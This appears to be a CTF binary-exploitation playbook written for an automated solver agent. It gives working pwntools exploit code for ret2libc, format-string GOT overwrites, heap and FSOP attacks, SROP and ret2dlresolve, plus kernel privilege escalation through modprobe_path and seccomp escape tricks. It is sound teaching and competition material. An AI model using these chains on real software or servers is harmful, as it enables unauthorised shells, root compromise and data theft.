# Binary exploitation (pwn) playbook

For a vulnerable binary (usually a Linux ELF served over `nc host port`, or local). Goal:
turn a memory-corruption bug into control of execution, then a shell or direct flag read.
Method: TRIAGE -> find the bug -> get control of the instruction pointer -> defeat the
mitigations -> build the chain -> pop a shell -> `cat flag`.

Pull prior art: `prior-art-query.py --corpus ~/.parvsec/prior-art/ctf-writeups --category pwn --keyword "<rop|heap|fmt>"`.

---

## 0. Setup

```bash
python3 {plugin_root}/scripts/ensure-tool.py pwntools ROPgadget ropper one_gadget gdb seccomp-tools
file ./chall; checksec --file=./chall
rabin2 -zI ./chall; nm ./chall           # strings, symbols: win/system/bin/sh?
strings ./chall | grep -i "glibc\|libc"  # libc version hints
```

## 1. Triage: checksec decision tree

Run `checksec --file=./chall` first. The output dictates the entire strategy.

| NX | PIE | Canary | RELRO | Strategy |
|----|-----|--------|-------|----------|
| off | off | off | any | Shellcode on stack. Simplest. |
| on | off | off | Partial | ret2win or ret2libc via fixed addresses. GOT overwrite if you have a write primitive. |
| on | off | on | Partial | Leak canary (fmt string / brute force on forking server), then ret2libc. GOT overwrite for fmt string. |
| on | on | off | Full | Leak PIE base first, then ROP. No GOT overwrite; target return addresses or FSOP. |
| on | on | on | Full | Hardest. Leak canary + PIE + libc. Target: return addr overwrite, FSOP, `_IO_list_all`, TLS `dtor_list`. |

**ASLR** is runtime (almost always on in CTF). libc/stack/heap addresses change each run. You need a leak.

**glibc 2.34+ (2021) removed `__free_hook`/`__malloc_hook`**. The classic hook-overwrite is dead on modern targets. Post-2.34 targets: FSOP / `_IO_list_all` / `__exit_funcs` / TLS `dtor_list` / return-address overwrite.

## 2. Find the bug

| Pattern | Indicator | Primitive |
|---------|-----------|-----------|
| Stack overflow | `gets`/`read`/`scanf("%s")`/`strcpy` into fixed buffer | Control RIP |
| Format string | `printf(user)` directly | Leak + arbitrary write |
| Heap UAF | malloc/free without NULL, dangling pointer | Arbitrary write via tcache/fastbin |
| Heap double-free | free same chunk twice | tcache/fastbin poisoning |
| Off-by-one/null | One-byte overflow past buffer | House of Einherjar, backward consolidation |
| Integer overflow | Signed/unsigned confusion, truncation | OOB access, size bypass |
| Array OOB | Missing bounds check on index | Read/write adjacent memory |

## 3. Stack overflow workflow

**Step 1: Find offset to saved RIP.**
```bash
# Generate pattern, send to binary, read crash value
python3 -c "from pwn import *; print(cyclic(200).decode())"
# After crash:
python3 -c "from pwn import *; print(cyclic_find(0x61616168))"
```
Or automated via corefile:
```python
def find_offset():
    p = process('./chall', level='warn')
    p.sendlineafter(b'>', cyclic(500))
    p.wait()
    return cyclic_find(p.corefile.read(p.corefile.sp, 4))  # x64
    # x86: cyclic_find(p.corefile.pc)
```
From disassembly: buffer at `rbp - N`, return addr at `rbp + 8`, offset = N + 8.

**Step 2: Pick the chain** (easiest first).

### 3a. ret2win
A `win()`/`get_flag()` function exists. Overwrite RIP with its address.
```python
payload = b"A" * offset + p64(ret) + p64(win_addr)
# ret gadget for 16-byte stack alignment (MOVAPS fix)
```
If win takes a parameter: `pop rdi; ret` + magic value + win_addr.

### 3b. ret2libc (two-stage leak + shell)
```python
from pwn import *
e = ELF("./chall"); libc = ELF("./libc.so.6"); context.binary = e
p = remote("host", 1337)
rop = ROP(e)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET = rop.find_gadget(['ret'])[0]

# Stage 1: leak libc via puts(GOT['puts']), return to vuln
p.sendline(b"A"*offset + flat(POP_RDI, e.got['puts'], e.plt['puts'], e.sym['main']))
leak = u64(p.recvline().strip().ljust(8, b"\0"))
libc.address = leak - libc.sym['puts']
log.info(f"libc base: {hex(libc.address)}")

# Stage 2: system("/bin/sh") with stack alignment
p.sendline(b"A"*offset + flat(
    RET,                                    # MOVAPS alignment
    POP_RDI, next(libc.search(b"/bin/sh")),
    libc.sym['system']
))
p.interactive()
```

**MOVAPS crash** = SIGSEGV in `movaps` inside libc. Fix: add one extra `ret` gadget before the chain. Modern glibc requires 16-byte stack alignment before `call`.

**Libc identification**: leak lower 3 nibbles of a GOT entry, look up at `libc.rip` or `libc-database`.

**one_gadget**: `one_gadget ./libc.so.6` gives single-address `execve("/bin/sh")` if its constraints hold.

### 3c. Raw syscall ROP (when system()/execve() crash due to CET/IBT)
```python
# execve("/bin/sh", NULL, NULL) = syscall 59
payload = flat(
    pop_rax, 59,
    pop_rdi, binsh_addr,
    pop_rsi, 0,
    pop_rdx_rbx, 0, 0,   # pop rdx; pop rbx; ret (common in modern glibc)
    syscall_ret
)
```
Note: `pop rdx; ret` is rare in modern libc. Look for `pop rdx; pop rbx; ret` instead.

### 3d. Canary bypass
- **Format string leak**: `%<offset>$p` to leak canary (looks like `0x...00`, null byte at LSB).
- **Brute force on forking servers**: canary is constant per fork. Brute 1 byte at a time (7 * 256 attempts max for 7 unknown bytes; LSB is always `\x00`).
- **Canary null-byte overwrite**: overflow to overwrite canary's null byte, then leak via string output. Restore canary in final payload.

Deep dive: `{external_skills}/ctf-pwn/overflow-basics.md`

## 4. Format string workflow

**Detect**: send `%p.%p.%p`. If hex addresses appear in output, `printf(user_input)` is confirmed.

**Step 1: Find your offset.** Send `AAAA%7$p`, `AAAA%8$p`, etc. When output contains `0x41414141`, that offset is where your input lands.

**Step 2: Leak everything.**
```python
# Leak canary, PIE base, libc return address
for i in range(1, 50):
    p.sendline(f"%{i}$p".encode())
    print(f"offset {i}: {p.recvline()}")
# Canary ~ offset 39 (0x...00 pattern)
# Saved RBP ~ offset 40
# Return addr ~ offset 41-43
```

**Step 3: Write via `%n` family.**

| Specifier | Bytes written | Use case |
|-----------|---------------|----------|
| `%n` | 4 | 32-bit values |
| `%hn` | 2 | Split writes (most common) |
| `%hhn` | 1 | Precise byte writes |
| `%lln` | 8 | Full 64-bit (clears upper bytes) |

**pwntools shortcut:**
```python
from pwn import fmtstr_payload
payload = fmtstr_payload(offset, {target_addr: value})
```

**GOT overwrite (Partial RELRO + no PIE):**
```python
win = 0x4011f6
got_printf = 0x404018
# Write win address to printf@GOT so next printf(user) calls system(user)
fmt = f'%{win}c%8$lln'.encode().ljust(16, b'X') + p64(got_printf)
```

**Blind pwn (no binary):** Leak stack via `%p`, discover canary/PIE/libc, dump GOT via `%s` reads, identify libc at `libc.rip`, compute offsets.

**Filter bypass tricks:**
- `%%%p` when single `%` is stripped
- `__printf_chk` blocks `%n` with positional args: use sequential `%p` for leaks instead
- ROT13/Caesar-encoded input: pre-encode format string with inverse transform

Deep dive: `{external_skills}/ctf-pwn/format-string.md`

## 5. Heap exploitation taxonomy

**Decision tree:**
```
UAF available?
  Yes -> tcache poisoning (glibc 2.26+) or fastbin dup (older)
  No  -> continue

Double-free possible?
  Yes -> tcache double-free (2.26-2.31 trivial, 2.32+ needs safe-linking bypass)
       -> fastbin dup (older glibc)
  No  -> continue

Off-by-one / null byte overflow?
  Yes -> House of Einherjar (backward consolidation via cleared PREV_INUSE)
  No  -> continue

Heap overflow (arbitrary size)?
  Yes -> House of Force (old glibc, overwrite top chunk size)
       -> Overlapping chunks via size corruption
  No  -> continue

Need to forge a free chunk?
  Yes -> House of Spirit (fake chunk on stack/controlled memory)
  No  -> continue

No free() available?
  Yes -> House of Orange (corrupt top chunk to force free into unsorted bin)
```

**Post-exploitation targets (after getting arbitrary write):**
```
glibc < 2.34:  __free_hook / __malloc_hook -> system / one_gadget
glibc >= 2.34: FSOP (House of Apple 2) / __exit_funcs / TLS dtor_list
Partial RELRO: GOT overwrite
Any:           return address on stack
```

### 5a. tcache poisoning (glibc 2.26+)
UAF or double-free on a tcache-sized chunk (< 0x410). Overwrite freed chunk's `fd` pointer with target address. Next two mallocs: first returns the freed chunk, second returns the target.

**Safe-linking (glibc 2.32+):** tcache fd is mangled: `fd = ptr ^ (chunk_addr >> 12)`.
```python
# To poison: mangle the target
mangled_fd = target_addr ^ (current_chunk_addr >> 12)
```
You need a heap leak to compute the mangling key.

### 5b. House of Apple 2 (glibc 2.34+, FSOP)
The modern post-hook technique. Fake a `_IO_FILE` structure, overwrite `_IO_list_all` to point to it. `exit()` triggers the chain.

```python
# Trigger: exit() -> _IO_flush_all_lockp -> _IO_wfile_overflow
#       -> _IO_wdoallocbuf -> _IO_WDOALLOCATE(fp) -> system(fp)
# fp starts with " sh\x00" so system(fp) runs "sh"

fake_file = flat({
    0x00: b' sh\x00',           # _flags (becomes system argument)
    0x20: p64(0),                # _IO_write_base = 0
    0x28: p64(1),                # _IO_write_ptr > write_base (triggers overflow)
    0x88: p64(heap_addr),        # _lock (must be valid writable addr)
    0xa0: p64(wide_data_addr),   # _wide_data pointer
    0xd8: p64(io_wfile_jumps),   # vtable = _IO_wfile_jumps
}, filler=b'\x00')
# _wide_data and _wide_vtable must also be forged (see deep dive)
```

**SUID variant:** `system("/bin/sh")` fails because dash drops privs. Use `setcontext` to pivot to ROP chain calling `setuid(0)` first.

### 5c. House of Einherjar (off-by-one null)
Off-by-one NUL clears `PREV_INUSE` of next chunk. Forge a self-referencing fake chunk (fd/bk/fd_nextsize/bk_nextsize all point to self). Free triggers backward consolidation into the fake chunk, creating overlapping allocations.

### 5d. Unsorted bin attack
Corrupt freed unsorted bin chunk's `bk` to `target - 0x10`. When chunk is removed from unsorted bin, `target` gets `main_arena+88` written to it. Used to corrupt `_IO_buf_end` of stdin (enables overwrite of `__malloc_hook`) or other libc globals.

Deep dive: `{external_skills}/ctf-pwn/heap-techniques.md` (House of Apple 2, Einherjar, Orange, Spirit, Force, classic unlink, musl, tcache stashing)
Deep dive: `{external_skills}/ctf-pwn/heap-techniques-2.md` (CTF-specific tcache/fastbin/UAF variants)

## 6. FSOP (File Stream Oriented Programming)

For when hooks are dead (glibc 2.34+) or Full RELRO blocks GOT overwrite. Target libc's FILE structures.

**Key targets:**
- `_IO_list_all`: overwrite to point to fake FILE (House of Apple 2, triggered by `exit()`)
- `stdout` struct: fastbin/tcache poisoning to overlap stdout, hijack vtable
- `stdin._IO_buf_base`: null-byte overwrite redirects stdin input into FILE struct itself

**stdout vtable hijack (PIE + Full RELRO):**
Use 0x7f byte in stdout region as fake fastbin chunk size. Double-free to get allocation overlapping stdout. Two-stage vtable hijack: vtable -> `gets()` (reads new vtable + command), then vtable -> `system()`.

**glibc 2.24+ vtable validation bypass:** vtable must point within `_IO_vtables` section. Bypass via two-hop dereference through unchecked sub-function entries.

Deep dive: `{external_skills}/ctf-pwn/heap-fsop.md`

## 7. SROP (Sigreturn-Oriented Programming)

**When to use:** You have a `syscall; ret` gadget and stack control, but few other gadgets. SROP needs only: (1) set rax=15, (2) call `syscall` to trigger `sigreturn`, which loads ALL registers from a fake signal frame you place on the stack.

```python
from pwn import *
frame = SigreturnFrame()
frame.rax = 59               # execve
frame.rdi = binsh_addr        # "/bin/sh"
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_addr

payload = b"A" * offset
payload += p64(pop_rax_ret) + p64(15)   # sigreturn syscall number
payload += p64(syscall_ret)
payload += bytes(frame)
```

**UTF-8 constrained SROP:** When payload passes through UTF-8 validation (Rust binaries), multi-byte UTF-8 sequences can span adjacent signal frame fields. Set a leader byte (0xC0-0xF7) as the last byte of one field so continuation bytes in the next field form a valid sequence.

Deep dive: `{external_skills}/ctf-pwn/rop-advanced.md` (SROP with UTF-8 constraints)

## 8. ret2dlresolve (no libc leak needed)

**When to use:** No libc leak available, Partial RELRO. Forge `Elf64_Rela` + `Elf64_Sym` + dynstr in writable memory (BSS). The dynamic linker resolves any libc function for you.

```python
from pwn import *
rop = ROP(elf)
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop.read(0, dlresolve.data_addr)   # read forged structs to BSS
rop.ret2dlresolve(dlresolve)       # trigger resolution

io.sendline(flat({offset: rop.chain()}))
io.sendline(dlresolve.payload)
```

**64-bit complication:** VERSYM check. Overwrite `link_map->l_info[DT_VERSYM]` (at `link_map + 0x1c8`) with NULL to skip version validation. Read `link_map` address from `GOT[1]`.

**Requirements:** Partial RELRO only. Full RELRO resolves all symbols at load time, defeating this.

Deep dive: `{external_skills}/ctf-pwn/rop-advanced.md` (ret2dl_resolve 64-bit)

## 9. Advanced ROP techniques

### 9a. Stack pivot (xchg rax,esp / leave;ret)
When overflow is too small for a full ROP chain. Redirect RSP to attacker-controlled memory.

- **xchg rax,esp:** `pop rax; ret` + controlled address + `xchg rax, esp; ret`. Stack moves to that address (truncated to 32-bit).
- **leave;ret:** Overwrite saved RBP with target address. `leave` = `mov rsp, rbp; pop rbp`. Two pivots can bootstrap from BSS: first pivot writes a mini-ROP that calls `fgets`/`read` to load the full chain.

### 9b. ret2csu (__libc_csu_init)
Universal 3-argument call without libc gadgets. `__libc_csu_init` contains two gadget sequences that control `rdx`, `rsi`, `edi` and call any GOT function. Present in nearly all dynamically linked ELFs.

### 9c. .fini_array hijack
Writable `.fini_array` + arbitrary write. When `main()` returns, entries are called as function pointers. Works even with Full RELRO (different section).

### 9d. ret2vdso
Statically-linked binary with no useful gadgets. Dump the kernel vDSO (find base via `AT_SYSINFO_EHDR` = auxv type `0x21`on the stack), extract gadgets from it. vDSO is kernel-specific; always dump the remote one.

### 9e. Vsyscall as NOP-ret
Fixed address `0xffffffffff600000` region, each entry ends with `ret`. Use as known-address NOP-ret gadgets when PIE blocks everything else. Only on older kernels.

Deep dive: `{external_skills}/ctf-pwn/rop-and-shellcode.md` (ret2csu, exotic gadgets, stack pivot, bad-char XOR)
Deep dive: `{external_skills}/ctf-pwn/rop-advanced.md` (double stack pivot, .fini_array, ret2vdso, vsyscall)

## 10. Kernel exploitation

**Environment:** QEMU VM with vulnerable kernel module. Exploit runs as unprivileged user, goal is root.

**Recon:**
```bash
# Check mitigations in QEMU launch script
grep -E "smep|smap|kaslr|kpti|oops" run.sh
# Extract vmlinux for gadgets
./extract-vmlinux ./bzImage > vmlinux
ROPgadget --binary vmlinux > gadgets.txt
# Check FGKASLR: readelf -S vmlinux | tail (30 sections = off, 36000+ = on)
```

**KASLR bypass:** Leak via dmesg (if `oops!=panic`), `/proc/kallsyms` (if readable), or `__ksymtab` (survives FGKASLR since it is in `.rodata`, not randomized per-function).

**SMEP/SMAP bypass:** Cannot execute/access userland memory from kernel. Must use kernel ROP. With SMEP off, ret2usr is trivial.

**Heap spray structures (match kmalloc cache size):**
| Structure | Cache | Trigger |
|-----------|-------|---------|
| `tty_struct` | kmalloc-1024 | `open("/dev/ptmx")` |
| `seq_operations` | kmalloc-32 | `open("/proc/self/stat")` |
| `poll_list` | kmalloc-32~1024 | `poll()` |
| `user_key_payload` | kmalloc-32~1024 | `add_key()` |

**Privilege escalation (pick one):**
1. **ret2usr (no SMEP/SMAP):** Jump to userland function calling `prepare_kernel_cred(0)` + `commit_creds()`, then `swapgs; iretq` back to userland.
2. **Kernel ROP (SMEP on):** ROP chain: `pop rdi; ret` + 0 + `prepare_kernel_cred` + `mov rdi, rax; ret` + `commit_creds` + `swapgs; pop; ret` + `iretq` + saved userland state.
3. **modprobe_path overwrite:** AAW overwrites `modprobe_path` with `/tmp/evil.sh`. Execute a malformed binary (first 4 bytes non-printable). Kernel runs evil.sh as root.
4. **core_pattern overwrite:** AAW writes `|/tmp/evil.sh` to `core_pattern`. Crash any process to trigger root exec.

**Save userland state before exploit:**
```c
unsigned long user_cs, user_ss, user_sp, user_rflags;
void save_state() {
    __asm__("mov %0, cs; mov %1, ss; mov %2, rsp; pushf; pop %3;"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_sp), "=r"(user_rflags));
}
```

**KPTI bypass:** Cannot `iretq` directly to userland with KPTI. Use `swapgs_restore_regs_and_return_to_usermode` trampoline from kernel, or trigger a signal handler as the return target.

Deep dive: `{external_skills}/ctf-pwn/kernel.md` (environment, heap spray, modprobe, core_pattern)
Deep dive: `{external_skills}/ctf-pwn/kernel-techniques.md` (tty_struct kROP, userfaultfd, cross-cache)
Deep dive: `{external_skills}/ctf-pwn/kernel-bypass.md` (KASLR, FGKASLR, KPTI, SMEP/SMAP bypass)

## 11. Sandbox / seccomp escape

### 11a. Seccomp bypass
```bash
seccomp-tools dump ./binary   # dump BPF filter rules
```

**Common bypasses:**
- **Alternative syscalls:** `openat` (257), `openat2` (437), `sendfile` (40), `readv`/`writev` when `open`/`read` blocked.
- **RETF architecture switch (x64 to x32):** `retf` with `CS=0x23` switches to 32-bit mode. 32-bit syscall numbers differ (`open=5`, `read=3`, `write=4` via `int 0x80`). Seccomp filters for `AUDIT_ARCH_X86_64` do not check 32-bit syscalls. Requires `mprotect` to make BSS executable for 32-bit shellcode.
- **x32 ABI aliasing:** syscall numbers with bit 30 set (`0x40000000 | 59` for execve). Passes filters checking exact match on standard numbers. Requires kernel `CONFIG_X86_X32=y`.
- **Time-based blind exfil:** When all output syscalls blocked, compare flag bytes against guesses; burn CPU on match. Response time reveals correct guess.

### 11b. Custom VM / emulator escape
Look for: OOB read/write in VM opcodes (no bounds check on register/memory access), `eval()` in print/output handlers, function pointer arrays without bounds checking.

### 11c. process_vm_readv bypass
Sandbox validates paths via `process_vm_readv`. Map memory with `PROT_READ` only (not remotely readable). Validation fails silently, path check bypassed.

### 11d. /proc/self/mem write
Arbitrary file write primitive + writable `/proc/self/mem` = direct code injection. Bypasses page protections (kernel writes through page tables).

Deep dive: `{external_skills}/ctf-pwn/sandbox-escape.md`
Deep dive: `{external_skills}/ctf-pwn/rop-advanced.md` (RETF, x32 ABI, time-based blind shellcode)

## 12. Pwntools template

```python
from pwn import *

context.binary = elf = ELF('./chall')
libc = ELF('./libc.so.6')
context.log_level = 'info'

def conn():
    if args.GDB:
        return gdb.debug([elf.path], gdbscript='b *main+100\nc')
    elif args.REMOTE:
        return remote('host', 1337)
    return process(elf.path)

io = conn()

# --- Find offset ---
# offset = find_offset()  # use corefile method above

# --- Gadgets ---
rop = ROP(elf)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET     = rop.find_gadget(['ret'])[0]

# --- Stage 1: Leak libc ---
io.sendline(b"A" * offset + flat(
    POP_RDI, elf.got['puts'],
    elf.plt['puts'],
    elf.sym['main']
))
leak = u64(io.recvline().strip().ljust(8, b"\0"))
libc.address = leak - libc.sym['puts']
log.success(f"libc @ {hex(libc.address)}")

# --- Stage 2: Shell ---
io.sendline(b"A" * offset + flat(
    RET,
    POP_RDI, next(libc.search(b"/bin/sh")),
    libc.sym['system']
))

# --- Shell interaction ---
import time; time.sleep(1)
io.sendline(b"cat /flag* flag* 2>/dev/null")
io.interactive()
```

## 13. Gadget hunting

```bash
ROPgadget --binary ./chall | grep "pop rdi"
ROPgadget --binary ./chall | grep "pop rsi"
ROPgadget --binary ./chall | grep "pop rdx"
ROPgadget --binary ./chall | grep "syscall"
ropper -f ./chall --search "pop rdi"
one_gadget ./libc.so.6
```

**Hidden gadgets:** CMP/MOV/TEST instructions with large immediates encode useful byte sequences. pwntools `ROP(elf)` finds these automatically. Check `cmp $0xc35e415f` type instructions for embedded `pop rdi; ret` etc.

**rdx control:** After `puts()`, rdx is clobbered to 1. Solutions: `pop rdx; pop rbx; ret` from libc, ret2csu, or canary XOR epilogue (`xor rdx, fs:28h` zeros rdx when canary intact).

## 14. GDB integration (non-interactive)

The solver cannot launch interactive GDB. All GDB usage MUST be batch-mode.
Full reference: `Read {plugin_root}/data/scaffolds/gdb-non-interactive.md`.

**When to use GDB (not just static analysis):**
- Offset finding failed via pwntools corefile (e.g., binary doesn't crash cleanly)
- Need to inspect heap state at a specific program point
- Need to trace execution flow through anti-debug or obfuscation
- Need to verify gadget behavior before building the chain
- Need to inspect canary/PIE/libc values at runtime

**Quick patterns:**
```bash
# Disassemble + find win function
gdb -batch -ex "info functions" -ex "disassemble main" ./chall

# Inspect crash state
timeout 10 gdb -batch -ex "run" -ex "bt" -ex "info registers" ./chall < /tmp/payload

# Heap state at breakpoint (pwndbg)
timeout 15 gdb -batch -ex "set pagination off" -ex "break *main+200" \
    -ex "run" -ex "heap" -ex "bins" -ex "vis_heap_chunks" ./chall

# Verify gadget works
gdb -batch -ex "x/3i 0x401234" ./chall
```

**Apple Silicon:** Native GDB cannot debug x86-64 ELFs. Use the Docker sandbox:
```bash
docker run --rm -v "$PWD:/work" -w /work parvsec-ctf:latest \
    gdb -batch -ex "disassemble main" ./chall
```

## 15. Discipline

1. `checksec` first. It dictates the whole strategy.
2. Find the offset with a cyclic pattern before anything else.
3. Prefer: ret2win -> ret2libc -> ROP -> heap, in ascending difficulty.
4. Test locally against the provided libc before firing at remote.
5. `p.interactive()` after shell. `sleep(1)` before sending commands.
6. Always use `timeout N gdb -batch ...`. Never launch GDB without a timeout.
7. On Apple Silicon, run GDB inside the Docker sandbox for x86-64 binaries.
8. Record the primitive + chain: `ctf-learn record-lesson --category pwn`.
